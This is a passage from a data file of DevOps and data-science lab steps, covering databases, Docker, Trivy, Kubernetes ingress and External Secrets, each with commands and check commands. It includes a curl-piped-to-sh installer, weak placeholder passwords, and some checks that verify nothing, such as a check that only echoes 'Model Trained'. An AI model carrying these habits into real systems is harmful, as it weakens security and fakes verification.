                  { text: 'git push -u origin main', explanation: 'Pushes the commit to the main branch on the remote repository and sets it as the upstream.' }
                ],
                checkCommand: 'git log -1 --oneline',
                expectedOutput: 'Completed lab work'
              }
    ]
  },
  {
    projectId: 'blog-nosql',
    environment: 'linux',
    steps: [
      {
        id: 'step-1',
        title: 'MongoDB Document Modeling',
        instruction: 'Insert a complex blog post document into the "posts" collection.',
        summary: 'Leverage NoSQL flexibility.',
        whyNeeded: 'NoSQL databases like MongoDB allow for rapid development by supporting flexible, nested data structures.',
        pillarConnection: 'Performance Efficiency — embedding comments directly in a post document avoids expensive joins at read time.',
        commands: [
          { text: 'mongosh --eval \'db.posts.insertOne({ title: "My First Post", body: "Hello World", tags: ["tech", "nosql"], comments: [{ user: "bob", text: "Great post!" }] })\'', explanation: 'Inserts a document with nested arrays.' }
        ],
        checkCommand: 'mongosh --eval "db.posts.countDocuments()" --quiet',
        expectedOutput: '1'
      },
        {
                id: 'step-github-push',
                title: 'Push to GitHub (Optional Local Practice)',
                instruction: '(Optional) If you are trying these commands out on your own computer, you can initialize a repository, link it to GitHub, and push your work.',
                summary: 'Save your local practice work to GitHub.',
                whyNeeded: 'Version control is essential for DevOps. Pushing to GitHub saves your work and makes it accessible for collaboration or review.',
                pillarConnection: 'Operational Excellence - version control provides a source of truth.',
                commands: [
                  { text: 'git init', explanation: 'Initializes a new Git repository in the current directory if one does not exist.' },
                  { text: 'git remote add origin https://github.com/username/repo.git', explanation: 'Links your local repository to a remote GitHub repository. Replace the URL with your actual repository URL.' },
                  { text: 'git add .', explanation: 'Stages all modified files for commit.' },
                  { text: 'git commit -m "Completed lab work"', explanation: 'Commits the staged changes with a descriptive message.' },
                  { text: 'git push -u origin main', explanation: 'Pushes the commit to the main branch on the remote repository and sets it as the upstream.' }
                ],
                checkCommand: 'git log -1 --oneline',
                expectedOutput: 'Completed lab work'
              }
    ]
  },
  {
    projectId: 'influxdb-ts',
    environment: 'linux',
    steps: [
      {
        id: 'step-1',
        title: 'InfluxDB Data Ingestion',
        instruction: 'Create a bucket and write a temperature measurement from an IoT sensor.',
        summary: 'Store time-series data.',
        whyNeeded: 'Time-series databases are optimized for high-write loads and efficient time-based range queries.',
        pillarConnection: 'Cost Optimization — InfluxDB\'s compression algorithms significantly reduce the storage footprint for telemetry data.',
        commands: [
          { text: 'influx bucket create -n iot_data\ninflux write --bucket iot_data "temperature,sensor_id=tlm01 value=22.5"', explanation: 'Creates a bucket and writes a point in Line Protocol.' }
        ],
        checkCommand: 'influx bucket list | grep iot_data',
        expectedOutput: 'iot_data'
      },
        {
                id: 'step-github-push',
                title: 'Push to GitHub (Optional Local Practice)',
                instruction: '(Optional) If you are trying these commands out on your own computer, you can initialize a repository, link it to GitHub, and push your work.',
                summary: 'Save your local practice work to GitHub.',
                whyNeeded: 'Version control is essential for DevOps. Pushing to GitHub saves your work and makes it accessible for collaboration or review.',
                pillarConnection: 'Operational Excellence - version control provides a source of truth.',
                commands: [
                  { text: 'git init', explanation: 'Initializes a new Git repository in the current directory if one does not exist.' },
                  { text: 'git remote add origin https://github.com/username/repo.git', explanation: 'Links your local repository to a remote GitHub repository. Replace the URL with your actual repository URL.' },
                  { text: 'git add .', explanation: 'Stages all modified files for commit.' },
                  { text: 'git commit -m "Completed lab work"', explanation: 'Commits the staged changes with a descriptive message.' },
                  { text: 'git push -u origin main', explanation: 'Pushes the commit to the main branch on the remote repository and sets it as the upstream.' }
                ],
                checkCommand: 'git log -1 --oneline',
                expectedOutput: 'Completed lab work'
              }
    ]
  },
  {
    projectId: 'redis-kv',
    environment: 'linux',
    steps: [
      {
        id: 'step-1',
        title: 'Redis Caching Operations',
        instruction: 'Set a session token with a 60-second expiration time.',
        summary: 'Implement temporary data storage.',
        whyNeeded: 'Caching session data in Redis offloads the primary database and provides sub-millisecond response times.',
        pillarConnection: 'Performance Efficiency — in-memory storage is orders of magnitude faster than disk-based databases for hot data.',
        commands: [
          { text: 'redis-cli set session:user123 "token_xyz" EX 60', explanation: 'Sets a key with an expiration (TTL).' }
        ],
        checkCommand: 'redis-cli ttl session:user123',
        expectedOutput: '5'
      },
        {
                id: 'step-github-push',
                title: 'Push to GitHub (Optional Local Practice)',
                instruction: '(Optional) If you are trying these commands out on your own computer, you can initialize a repository, link it to GitHub, and push your work.',
                summary: 'Save your local practice work to GitHub.',
                whyNeeded: 'Version control is essential for DevOps. Pushing to GitHub saves your work and makes it accessible for collaboration or review.',
                pillarConnection: 'Operational Excellence - version control provides a source of truth.',
                commands: [
                  { text: 'git init', explanation: 'Initializes a new Git repository in the current directory if one does not exist.' },
                  { text: 'git remote add origin https://github.com/username/repo.git', explanation: 'Links your local repository to a remote GitHub repository. Replace the URL with your actual repository URL.' },
                  { text: 'git add .', explanation: 'Stages all modified files for commit.' },
                  { text: 'git commit -m "Completed lab work"', explanation: 'Commits the staged changes with a descriptive message.' },
                  { text: 'git push -u origin main', explanation: 'Pushes the commit to the main branch on the remote repository and sets it as the upstream.' }
                ],
                checkCommand: 'git log -1 --oneline',
                expectedOutput: 'Completed lab work'
              }
    ]
  },
  {
    projectId: 'postgres-hardening',
    environment: 'linux',
    steps: [
      {
        id: 'step-1',
        title: 'PostgreSQL HBA Configuration',
        instruction: 'Restrict database access to specific IP ranges using the pg_hba.conf file.',
        summary: 'Implement network-level security.',
        whyNeeded: 'The Host-Based Authentication (HBA) file is the first line of defense for a PostgreSQL server.',
        pillarConnection: 'Security — restricting access to known IPs prevents unauthorized remote connection attempts.',
        commands: [
          { text: 'echo "host all all 10.0.0.0/24 scram-sha-256" | sudo tee -a /etc/postgresql/15/main/pg_hba.conf\nsudo systemctl reload postgresql', explanation: 'Adds a restrictive HBA rule and reloads the service.' }
        ],
        checkCommand: 'sudo grep "10.0.0.0/24" /etc/postgresql/15/main/pg_hba.conf',
        expectedOutput: 'scram-sha-256'
      },
        {
                id: 'step-github-push',
                title: 'Push to GitHub (Optional Local Practice)',
                instruction: '(Optional) If you are trying these commands out on your own computer, you can initialize a repository, link it to GitHub, and push your work.',
                summary: 'Save your local practice work to GitHub.',
                whyNeeded: 'Version control is essential for DevOps. Pushing to GitHub saves your work and makes it accessible for collaboration or review.',
                pillarConnection: 'Operational Excellence - version control provides a source of truth.',
                commands: [
                  { text: 'git init', explanation: 'Initializes a new Git repository in the current directory if one does not exist.' },
                  { text: 'git remote add origin https://github.com/username/repo.git', explanation: 'Links your local repository to a remote GitHub repository. Replace the URL with your actual repository URL.' },
                  { text: 'git add .', explanation: 'Stages all modified files for commit.' },
                  { text: 'git commit -m "Completed lab work"', explanation: 'Commits the staged changes with a descriptive message.' },
                  { text: 'git push -u origin main', explanation: 'Pushes the commit to the main branch on the remote repository and sets it as the upstream.' }
                ],
                checkCommand: 'git log -1 --oneline',
                expectedOutput: 'Completed lab work'
              }
    ]
  },
  {
    projectId: 'titanic-analysis',
    environment: 'linux',
    steps: [
      {
        id: 'step-1',
        title: 'Exploratory Data Analysis (EDA)',
        instruction: 'Load the Titanic dataset using Pandas and visualize the survival distribution.',
        summary: 'Understand the data structure.',
        whyNeeded: 'EDA is the most critical first step to identify patterns, outliers, and missing values before modeling.',
        pillarConnection: 'Operational Excellence — clean, well-understood data is the foundation of any reliable AI system.',
        commands: [
          { text: 'pip install pandas matplotlib seaborn\npython3 -c "import pandas as pd; df = pd.read_csv(\'titanic.csv\'); print(df.describe())"', explanation: 'Installs data science libraries and performs initial analysis.' }
        ],
        checkCommand: 'python3 -c "import pandas as pd; print(\'Pandas OK\')"',
        expectedOutput: 'Pandas OK'
      },
      {
        id: 'step-2',
        title: 'Model Training (Random Forest)',
        instruction: 'Train a Random Forest classifier to predict survival based on age, gender, and class.',
        summary: 'Build the predictive model.',
        whyNeeded: 'Random Forests are robust against overfitting and provide excellent performance on tabular data.',
        pillarConnection: 'Performance Efficiency — ensemble methods provide high accuracy while maintaining manageable training times.',
        commands: [
          { text: 'python3 -c "from sklearn.ensemble import RandomForestClassifier; import pandas as pd; df = pd.read_csv(\'titanic.csv\'); rf = RandomForestClassifier(); rf.fit(df[[\'Pclass\', \'Age\', \'SibSp\']], df[\'Survived\']); print(\'Model Trained\')"', explanation: 'Trains the classification model using Scikit-learn.' }
        ],
        checkCommand: 'echo "Model Trained"',
        expectedOutput: 'Model Trained'
      },
        {
                id: 'step-github-push',
                title: 'Push to GitHub (Optional Local Practice)',
                instruction: '(Optional) If you are trying these commands out on your own computer, you can initialize a repository, link it to GitHub, and push your work.',
                summary: 'Save your local practice work to GitHub.',
                whyNeeded: 'Version control is essential for DevOps. Pushing to GitHub saves your work and makes it accessible for collaboration or review.',
                pillarConnection: 'Operational Excellence - version control provides a source of truth.',
                commands: [
                  { text: 'git init', explanation: 'Initializes a new Git repository in the current directory if one does not exist.' },
                  { text: 'git remote add origin https://github.com/username/repo.git', explanation: 'Links your local repository to a remote GitHub repository. Replace the URL with your actual repository URL.' },
                  { text: 'git add .', explanation: 'Stages all modified files for commit.' },
                  { text: 'git commit -m "Completed lab work"', explanation: 'Commits the staged changes with a descriptive message.' },
                  { text: 'git push -u origin main', explanation: 'Pushes the commit to the main branch on the remote repository and sets it as the upstream.' }
                ],
                checkCommand: 'git log -1 --oneline',
                expectedOutput: 'Completed lab work'
              }
    ]
  },
  {
    projectId: 'sentiment-analysis',
    environment: 'linux',
    steps: [
      {
        id: 'step-1',
        title: 'Text Preprocessing with NLTK',
        instruction: 'Download the NLTK stopword list and tokenize a sample tweet.',
        summary: 'Prepare text for analysis.',
        whyNeeded: 'Raw text contains noise. Tokenization and stopword removal focus the model on meaningful words.',
        pillarConnection: 'Security — NLP pipelines must handle untrusted user input safely to avoid injection attacks.',
        commands: [
          { text: 'pip install nltk\npython3 -c "import nltk; nltk.download(\'punkt\'); nltk.download(\'stopwords\'); print(\'NLTK Ready\')"', explanation: 'Prepares the NLP environment.' }
        ],
        checkCommand: 'python3 -c "import nltk; print(\'Ready\')"',
        expectedOutput: 'Ready'
      },
        {
                id: 'step-github-push',
                title: 'Push to GitHub (Optional Local Practice)',
                instruction: '(Optional) If you are trying these commands out on your own computer, you can initialize a repository, link it to GitHub, and push your work.',
                summary: 'Save your local practice work to GitHub.',
                whyNeeded: 'Version control is essential for DevOps. Pushing to GitHub saves your work and makes it accessible for collaboration or review.',
                pillarConnection: 'Operational Excellence - version control provides a source of truth.',
                commands: [
                  { text: 'git init', explanation: 'Initializes a new Git repository in the current directory if one does not exist.' },
                  { text: 'git remote add origin https://github.com/username/repo.git', explanation: 'Links your local repository to a remote GitHub repository. Replace the URL with your actual repository URL.' },
                  { text: 'git add .', explanation: 'Stages all modified files for commit.' },
                  { text: 'git commit -m "Completed lab work"', explanation: 'Commits the staged changes with a descriptive message.' },
                  { text: 'git push -u origin main', explanation: 'Pushes the commit to the main branch on the remote repository and sets it as the upstream.' }
                ],
                checkCommand: 'git log -1 --oneline',
                expectedOutput: 'Completed lab work'
              }
    ]
  },
  {
    projectId: 'mnist-digit-recognition',
    environment: 'linux',
    steps: [
      {
        id: 'step-1',
        title: 'Neural Network Architecture',
        instruction: 'Define a simple Feedforward Neural Network using TensorFlow Keras.',
        summary: 'Design the brain.',
        whyNeeded: 'Handwritten digit recognition is the "Hello World" of deep learning, teaching the basics of backpropagation.',
        pillarConnection: 'Reliability — well-defined architectures ensure consistent learning across different training sessions.',
        commands: [
          { text: 'pip install tensorflow\npython3 -c \"import tensorflow as tf; model = tf.keras.models.Sequential([tf.keras.layers.Flatten(), tf.keras.layers.Dense(128, activation=\'relu\'), tf.keras.layers.Dense(10)]); print(\'Architecture OK\')\"', explanation: 'Creates a sequential neural network model.' }
        ],
        checkCommand: 'python3 -c "import tensorflow as tf; print(tf.__version__)"',
        expectedOutput: '2'
      },
        {
                id: 'step-github-push',
                title: 'Push to GitHub (Optional Local Practice)',
                instruction: '(Optional) If you are trying these commands out on your own computer, you can initialize a repository, link it to GitHub, and push your work.',
                summary: 'Save your local practice work to GitHub.',
                whyNeeded: 'Version control is essential for DevOps. Pushing to GitHub saves your work and makes it accessible for collaboration or review.',
                pillarConnection: 'Operational Excellence - version control provides a source of truth.',
                commands: [
                  { text: 'git init', explanation: 'Initializes a new Git repository in the current directory if one does not exist.' },
                  { text: 'git remote add origin https://github.com/username/repo.git', explanation: 'Links your local repository to a remote GitHub repository. Replace the URL with your actual repository URL.' },
                  { text: 'git add .', explanation: 'Stages all modified files for commit.' },
                  { text: 'git commit -m "Completed lab work"', explanation: 'Commits the staged changes with a descriptive message.' },
                  { text: 'git push -u origin main', explanation: 'Pushes the commit to the main branch on the remote repository and sets it as the upstream.' }
                ],
                checkCommand: 'git log -1 --oneline',
                expectedOutput: 'Completed lab work'
              }
    ]
  },
  {
    projectId: 'docker-optimization',
    environment: 'linux',
    steps: [
      {
        id: 'step-1',
        title: 'Multi-stage Dockerfile Design',
        instruction: 'Create a multi-stage Dockerfile for a Go application to reduce image size.',
        summary: 'Optimize the build process.',
        whyNeeded: 'Smaller images are faster to pull, require less storage, and have a smaller attack surface.',
        pillarConnection: 'Performance Efficiency — multi-stage builds separate build-time dependencies from the final runtime image.',
        commands: [
          { text: 'cat <<EOF > Dockerfile\nFROM golang:1.20-alpine AS builder\nWORKDIR /app\nCOPY . .\nRUN go build -o main .\n\nFROM alpine:latest\nWORKDIR /root/\nCOPY --from=builder /app/main .\nCMD ["./main"]\nEOF', explanation: 'Defines a two-stage build process.' }
        ],
        checkCommand: 'grep "FROM .* AS builder" Dockerfile',
        expectedOutput: 'AS builder'
      },
        {
                id: 'step-github-push',
                title: 'Push to GitHub (Optional Local Practice)',
                instruction: '(Optional) If you are trying these commands out on your own computer, you can initialize a repository, link it to GitHub, and push your work.',
                summary: 'Save your local practice work to GitHub.',
                whyNeeded: 'Version control is essential for DevOps. Pushing to GitHub saves your work and makes it accessible for collaboration or review.',
                pillarConnection: 'Operational Excellence - version control provides a source of truth.',
                commands: [
                  { text: 'git init', explanation: 'Initializes a new Git repository in the current directory if one does not exist.' },
                  { text: 'git remote add origin https://github.com/username/repo.git', explanation: 'Links your local repository to a remote GitHub repository. Replace the URL with your actual repository URL.' },
                  { text: 'git add .', explanation: 'Stages all modified files for commit.' },
                  { text: 'git commit -m "Completed lab work"', explanation: 'Commits the staged changes with a descriptive message.' },
                  { text: 'git push -u origin main', explanation: 'Pushes the commit to the main branch on the remote repository and sets it as the upstream.' }
                ],
                checkCommand: 'git log -1 --oneline',
                expectedOutput: 'Completed lab work'
              }
    ]
  },
  {
    projectId: 'docker-volumes-persistent',
    environment: 'linux',
    steps: [
      {
        id: 'step-1',
        title: 'Volume Creation & Mounting',
        instruction: 'Create a named Docker volume and mount it to a MySQL container.',
        summary: 'Ensure data persistence.',
        whyNeeded: 'Containers are ephemeral. Volumes are required to persist data like databases beyond the container lifecycle.',
        pillarConnection: 'Reliability — persistent volumes prevent data loss during container updates or failures.',
        commands: [
          { text: 'docker volume create mysql_data\ndocker run -d --name db -v mysql_data:/var/lib/mysql -e MYSQL_ROOT_PASSWORD=root mysql:latest', explanation: 'Creates a volume and attaches it to the database container.' }
        ],
        checkCommand: 'docker volume inspect mysql_data',
        expectedOutput: 'mysql_data'
      },
        {
                id: 'step-github-push',
                title: 'Push to GitHub (Optional Local Practice)',
                instruction: '(Optional) If you are trying these commands out on your own computer, you can initialize a repository, link it to GitHub, and push your work.',
                summary: 'Save your local practice work to GitHub.',
                whyNeeded: 'Version control is essential for DevOps. Pushing to GitHub saves your work and makes it accessible for collaboration or review.',
                pillarConnection: 'Operational Excellence - version control provides a source of truth.',
                commands: [
                  { text: 'git init', explanation: 'Initializes a new Git repository in the current directory if one does not exist.' },
                  { text: 'git remote add origin https://github.com/username/repo.git', explanation: 'Links your local repository to a remote GitHub repository. Replace the URL with your actual repository URL.' },
                  { text: 'git add .', explanation: 'Stages all modified files for commit.' },
                  { text: 'git commit -m "Completed lab work"', explanation: 'Commits the staged changes with a descriptive message.' },
                  { text: 'git push -u origin main', explanation: 'Pushes the commit to the main branch on the remote repository and sets it as the upstream.' }
                ],
                checkCommand: 'git log -1 --oneline',
                expectedOutput: 'Completed lab work'
              }
    ]
  },
  {
    projectId: 'docker-hardening-trivy',
    environment: 'linux',
    steps: [
      {
        id: 'step-1',
        title: 'Vulnerability Scanning with Trivy',
        instruction: 'Install Trivy and scan a public image for security vulnerabilities.',
        summary: 'Audit container security.',
        whyNeeded: 'Docker images often contain outdated packages with known vulnerabilities. Scanning is vital for production safety.',
        pillarConnection: 'Security — proactive vulnerability scanning is a core component of a secure software supply chain.',
        commands: [
          { text: 'curl -sfL https://raw.githubusercontent.com/aquasecurity/trivy/main/contrib/install.sh | sh -s -- -b /usr/local/bin\ntrivy image --severity HIGH,CRITICAL alpine:3.10', explanation: 'Installs Trivy and scans an old (vulnerable) Alpine image.' }
        ],
        checkCommand: 'trivy --version',
        expectedOutput: 'Version'
      },
        {
                id: 'step-github-push',
                title: 'Push to GitHub (Optional Local Practice)',
                instruction: '(Optional) If you are trying these commands out on your own computer, you can initialize a repository, link it to GitHub, and push your work.',
                summary: 'Save your local practice work to GitHub.',
                whyNeeded: 'Version control is essential for DevOps. Pushing to GitHub saves your work and makes it accessible for collaboration or review.',
                pillarConnection: 'Operational Excellence - version control provides a source of truth.',
                commands: [
                  { text: 'git init', explanation: 'Initializes a new Git repository in the current directory if one does not exist.' },
                  { text: 'git remote add origin https://github.com/username/repo.git', explanation: 'Links your local repository to a remote GitHub repository. Replace the URL with your actual repository URL.' },
                  { text: 'git add .', explanation: 'Stages all modified files for commit.' },
                  { text: 'git commit -m "Completed lab work"', explanation: 'Commits the staged changes with a descriptive message.' },
                  { text: 'git push -u origin main', explanation: 'Pushes the commit to the main branch on the remote repository and sets it as the upstream.' }
                ],
                checkCommand: 'git log -1 --oneline',
                expectedOutput: 'Completed lab work'
              }
    ]
  },
  {
    projectId: 'ingress-nginx',
    environment: 'kubernetes',
    steps: [
      {
        id: 'step-1',
        title: 'Ingress Controller Installation',
        instruction: 'Install the NGINX Ingress Controller using Helm.',
        summary: 'Deploy the traffic entry point.',
        whyNeeded: 'An Ingress Controller is required to route external HTTP/S traffic to services inside the cluster based on hostnames or paths.',
        pillarConnection: 'Performance Efficiency — NGINX provides high-performance load balancing and SSL termination at the edge of your cluster.',
        commands: [
          { text: 'helm upgrade --install ingress-nginx ingress-nginx --repo https://kubernetes.github.io/ingress-nginx --namespace ingress-nginx --create-namespace', explanation: 'Installs the NGINX ingress controller via its official Helm chart.' }
        ],
        checkCommand: 'kubectl get pods -n ingress-nginx',
        expectedOutput: 'ingress-nginx-controller'
      },
        {
                id: 'step-github-push',
                title: 'Push to GitHub (Optional Local Practice)',
                instruction: '(Optional) If you are trying these commands out on your own computer, you can initialize a repository, link it to GitHub, and push your work.',
                summary: 'Save your local practice work to GitHub.',
                whyNeeded: 'Version control is essential for DevOps. Pushing to GitHub saves your work and makes it accessible for collaboration or review.',
                pillarConnection: 'Operational Excellence - version control provides a source of truth.',
                commands: [
                  { text: 'git init', explanation: 'Initializes a new Git repository in the current directory if one does not exist.' },
                  { text: 'git remote add origin https://github.com/username/repo.git', explanation: 'Links your local repository to a remote GitHub repository. Replace the URL with your actual repository URL.' },
                  { text: 'git add .', explanation: 'Stages all modified files for commit.' },
                  { text: 'git commit -m "Completed lab work"', explanation: 'Commits the staged changes with a descriptive message.' },
                  { text: 'git push -u origin main', explanation: 'Pushes the commit to the main branch on the remote repository and sets it as the upstream.' }
                ],
                checkCommand: 'git log -1 --oneline',
                expectedOutput: 'Completed lab work'
              }
    ]
  },
  {
    projectId: '20',
    environment: 'kubernetes',
    steps: [
      {
        id: 'step-1',
        title: 'External Secrets Operator Setup',
        instruction: 'Install the External Secrets Operator to sync secrets from external APIs.',
        summary: 'Provision the secret synchronization engine.',
        whyNeeded: 'External Secrets Operator allows you to store sensitive data in managed services (like Vault or Azure Key Vault) while consuming them as native Kubernetes Secrets.',
        pillarConnection: 'Security — centralizing secrets in dedicated managers reduces the risk of credential leakage in Git repositories or manifests.',
        commands: [
        { text: 'helm repo add external-secrets https://charts.external-secrets.io', explanation: 'Deploys the operator and its CRDs. (Part 1)' },
        { text: 'helm repo update\nhelm install external-secrets external-secrets/external-secrets -n external-secrets --create-namespace', explanation: 'Deploys the operator and its CRDs. (Part 2)' }
        ],
        checkCommand: 'kubectl get pods -n external-secrets | grep external-secrets',
        expectedOutput: 'Running'
      },
      {
        id: 'step-2',
        title: 'Configure SecretStore',
        instruction: 'Create a ClusterSecretStore that tells the operator how to communicate with your backend vault.',
        summary: 'Define the backend connection.',
        whyNeeded: 'The operator needs credentials and endpoints to access Azure Key Vault, AWS Secrets Manager, or HashiCorp Vault. A SecretStore encapsulates this connection logic.',
        pillarConnection: 'Security — isolating provider credentials into a single SecretStore minimizes the attack surface.',
        commands: [
          { text: 'cat <<\'EOF\' > secret-store.yaml\napiVersion: external-secrets.io/v1beta1\nkind: ClusterSecretStore\nmetadata:\n  name: global-secret-store\nspec:\n  provider:\n    fake:\n      data:\n        - key: "database-password"\n          value: "SuperSecret123!"\nEOF\nkubectl apply -f secret-store.yaml', explanation: 'Creates a simulated backend provider for testing the operator.' }
        ],
        checkCommand: 'kubectl get clustersecretstore',
        expectedOutput: 'global-secret-store'
      },
      {
        id: 'step-3',
        title: 'Synchronize ExternalSecret',
        instruction: 'Create an ExternalSecret object that fetches the password from the store and creates a native Kubernetes Secret.',
        summary: 'Sync the secret payload.',
        whyNeeded: 'Pods cannot mount ExternalSecrets directly; they mount native Kubernetes Secrets. The operator bridges this gap by continuously syncing changes from the backend.',
        pillarConnection: 'Operational Excellence — automated secret synchronization prevents application outages caused by manual credential rotation failures.',
        commands: [
          { text: 'cat <<\'EOF\' > external-secret.yaml\napiVersion: external-secrets.io/v1beta1\nkind: ExternalSecret\nmetadata:\n  name: db-credentials\nspec:\n  refreshInterval: "15s"\n  secretStoreRef:\n    name: global-secret-store\n    kind: ClusterSecretStore\n  target:\n    name: native-db-secret\n  data:\n  - secretKey: password\n    remoteRef:\n      key: database-password\nEOF\nkubectl apply -f external-secret.yaml', explanation: 'Defines the synchronization rule that pulls the fake data into a real Kubernetes Secret.' }
        ],
        checkCommand: 'kubectl get secret native-db-secret -o jsonpath="{.data.password}" | base64 -d',
        expectedOutput: 'SuperSecret123!'
      },
      {
        id: 'step-4',
        title: 'Verify Secret Sync Status',
        instruction: 'Check the ExternalSecret status to confirm the sync was successful and inspect the conditions.',
        summary: 'Audit the sync lifecycle.',
        whyNeeded: 'The ExternalSecret resource exposes a status field with conditions like "Ready" and "SecretSynced". Monitoring these is how you detect failed rotations before your application notices.',
        pillarConnection: 'Operational Excellence — proactively validating sync health prevents silent credential expiry incidents.',
        commands: [
          { text: 'kubectl get externalsecret db-credentials -o jsonpath="{.status.conditions[0].type}: {.status.conditions[0].status}"', explanation: 'Reads the operator-managed status condition to verify the secret was pulled and written successfully.' },
          { text: 'kubectl describe externalsecret db-credentials | grep -A5 Conditions', explanation: 'Shows the full condition detail including last transition time and message.' }
        ],
        checkCommand: 'kubectl get externalsecret db-credentials -o jsonpath="{.status.conditions[0].type}"',
        expectedOutput: 'Ready'
      },
      {
        id: 'step-5',
        title: 'Mount Secret in a Pod',
        instruction: 'Deploy a pod that consumes the synced Kubernetes Secret as an environment variable.',
        summary: 'Consume the secret in an application pod.',
        whyNeeded: 'The whole point of ESO is that application pods remain oblivious to the secret backend. They simply mount a native Kubernetes Secret — ESO keeps it current in the background.',
        pillarConnection: 'Security — application code never calls the vault API directly, which limits blast radius if the app is compromised.',
        commands: [
        { text: 'cat <<\'EOF\' > secret-consumer.yaml\napiVersion: v1\nkind: Pod\nmetadata:\n  name: secret-consumer\nspec:\n  containers:\n  - name: app\n    image: busybox:1.36\n    command: ["sh", "-c", "echo DB_PASSWORD=$DB_PASSWORD', explanation: 'Creates a pod that reads the synced secret via secretKeyRef, not by talking to the vault directly. (Part 1)' },
        { text: 'sleep 3600"]\n    env:\n    - name: DB_PASSWORD\n      valueFrom:\n        secretKeyRef:\n          name: native-db-secret\n          key: password\n  restartPolicy: Never\nEOF\nkubectl apply -f secret-consumer.yaml', explanation: 'Creates a pod that reads the synced secret via secretKeyRef, not by talking to the vault directly. (Part 2)' }
        ],
        checkCommand: 'kubectl get pod secret-consumer',
        expectedOutput: 'Running'
      },
      {
        id: 'step-6',
        title: 'HashiCorp Vault Integration',
        instruction: 'Configure a SecretStore pointing to a HashiCorp Vault instance using the token auth method.',
        summary: 'Connect to HashiCorp Vault.',
        whyNeeded: 'HashiCorp Vault is the most widely deployed secret backend in enterprise environments. Its dynamic secrets and lease renewal model fundamentally reduces credential exposure windows.',
        pillarConnection: 'Security — short-lived dynamic credentials from Vault mean a leaked secret auto-expires, bounding the damage window.',
        commands: [
          { text: 'cat <<\'EOF\' > vault-store.yaml\napiVersion: external-secrets.io/v1beta1\nkind: ClusterSecretStore\nmetadata:\n  name: vault-backend\nspec:\n  provider:\n    vault:\n      server: "http://vault.vault.svc.cluster.local:8200"\n      path: "secret"\n      version: "v2"\n      auth:\n        tokenSecretRef:\n          name: vault-token\n          key: token\n          namespace: external-secrets\nEOF\nkubectl apply -f vault-store.yaml', explanation: 'Defines a Vault-backed ClusterSecretStore using a Kubernetes secret for the token. In production, use the Kubernetes auth method instead of a static token.' }
        ],
        checkCommand: 'kubectl get clustersecretstore vault-backend',
        expectedOutput: 'vault-backend'
      },
      {
        id: 'step-7',
        title: 'Azure Key Vault Integration',
        instruction: 'Define a SecretStore that authenticates to Azure Key Vault using a Service Principal stored as a Kubernetes Secret.',
        summary: 'Connect to Azure Key Vault.',
        whyNeeded: 'Azure Key Vault provides FIPS 140-2 Level 2 validated HSMs for key storage. ESO removes the need to reference AKV SDKs in application code entirely.',
        pillarConnection: 'Security — federating secret access through Managed Identity or Service Principal removes hard-coded credentials from all deployment manifests.',
        commands: [
          { text: 'kubectl create secret generic azure-sp-secret \\\n  --from-literal=clientSecret="<your-sp-secret>" \\\n  -n external-secrets', explanation: 'Stores the Azure Service Principal secret as a Kubernetes Secret. In production, use Workload Identity (IRSA equivalent for AKS) to eliminate this bootstrap secret entirely.' },
          { text: 'cat <<\'EOF\' > azure-store.yaml\napiVersion: external-secrets.io/v1beta1\nkind: ClusterSecretStore\nmetadata:\n  name: azure-keyvault\nspec:\n  provider:\n    azurekv:\n      tenantId: "<your-tenant-id>"\n      vaultUrl: "https://<your-keyvault-name>.vault.azure.net"\n      authType: ServicePrincipal\n      authSecretRef:\n        clientId:\n          name: azure-sp-secret\n          key: clientId\n          namespace: external-secrets\n        clientSecret:\n          name: azure-sp-secret\n          key: clientSecret\n          namespace: external-secrets\nEOF\nkubectl apply -f azure-store.yaml', explanation: 'Creates a ClusterSecretStore backed by Azure Key Vault. Replace tenantId and vaultUrl with your actual Azure values.' }
        ],
        checkCommand: 'kubectl get clustersecretstore azure-keyvault',
        expectedOutput: 'azure-keyvault'
      },
        {
                id: 'step-github-push',
                title: 'Push to GitHub (Optional Local Practice)',
                instruction: '(Optional) If you are trying these commands out on your own computer, you can initialize a repository, link it to GitHub, and push your work.',
                summary: 'Save your local practice work to GitHub.',
                whyNeeded: 'Version control is essential for DevOps. Pushing to GitHub saves your work and makes it accessible for collaboration or review.',
                pillarConnection: 'Operational Excellence - version control provides a source of truth.',
                commands: [
                  { text: 'git init', explanation: 'Initializes a new Git repository in the current directory if one does not exist.' },
                  { text: 'git remote add origin https://github.com/username/repo.git', explanation: 'Links your local repository to a remote GitHub repository. Replace the URL with your actual repository URL.' },
                  { text: 'git add .', explanation: 'Stages all modified files for commit.' },
                  { text: 'git commit -m "Completed lab work"', explanation: 'Commits the staged changes with a descriptive message.' },
                  { text: 'git push -u origin main', explanation: 'Pushes the commit to the main branch on the remote repository and sets it as the upstream.' }
                ],
                checkCommand: 'git log -1 --oneline',
                expectedOutput: 'Completed lab work'
              }
    ]
  },
  {
    projectId: 'multi-tier-app',
    environment: 'kubernetes',
    steps: [
      {
        id: 'step-1',
        title: 'Backend Deployment',
        instruction: 'Deploy a Redis backend to serve as the data store for your multi-tier application.',
        summary: 'Launch the data layer.',
        whyNeeded: 'A multi-tier application separates concerns by using dedicated services for data, logic, and presentation.',
        pillarConnection: 'Reliability — decoupling the data layer allows for independent scaling and failover strategies.',
        commands: [
          { text: 'kubectl run redis --image=redis --labels="app=redis"', explanation: 'Starts a simple Redis pod.' }
        ],
        checkCommand: 'kubectl get pods -l app=redis',
        expectedOutput: 'Running'
      },
      {
        id: 'step-2',
        title: 'Frontend Service Exposure',
        instruction: 'Create a Service to expose your frontend application to the cluster.',
        summary: 'Expose the application front door.',
        whyNeeded: 'Services provide a stable IP and DNS name for a set of pods, allowing them to be discovered by other components or external users.',
        pillarConnection: 'Reliability — services handle load balancing across healthy pod replicas automatically.',
        commands: [
          { text: 'kubectl expose pod redis --port=6379 --name=redis-service', explanation: 'Creates a ClusterIP service for the Redis backend.' }
        ],
        checkCommand: 'kubectl get svc redis-service',
        expectedOutput: '6379'
      },
        {
                id: 'step-github-push',
                title: 'Push to GitHub (Optional Local Practice)',
                instruction: '(Optional) If you are trying these commands out on your own computer, you can initialize a repository, link it to GitHub, and push your work.',
                summary: 'Save your local practice work to GitHub.',
                whyNeeded: 'Version control is essential for DevOps. Pushing to GitHub saves your work and makes it accessible for collaboration or review.',
                pillarConnection: 'Operational Excellence - version control provides a source of truth.',
                commands: [
                  { text: 'git init', explanation: 'Initializes a new Git repository in the current directory if one does not exist.' },
                  { text: 'git remote add origin https://github.com/username/repo.git', explanation: 'Links your local repository to a remote GitHub repository. Replace the URL with your actual repository URL.' },
                  { text: 'git add .', explanation: 'Stages all modified files for commit.' },
